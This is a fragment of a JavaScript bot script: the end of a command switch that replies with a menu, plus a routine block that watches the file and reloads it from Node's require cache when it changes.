            
        default:
            await m.reply(menuText);
    }
}

// Safe file path retrieval and auto-reload
let file;
try {
    file = typeof __filename !== 'undefined' ? __filename : module.filename;
} catch (_) {
    file = null;
}

if (file) {
    const fs = require('fs');
    fs.watchFile(file, () => {
        fs.unwatchFile(file);
        console.log('\x1b[0;32m' + file + ' \x1b[1;32mupdated!\x1b[0m');
        delete require.cache[file];
        require(file);
    });
} else {
    console.warn('Could not determine current file path for auto-reload.');
}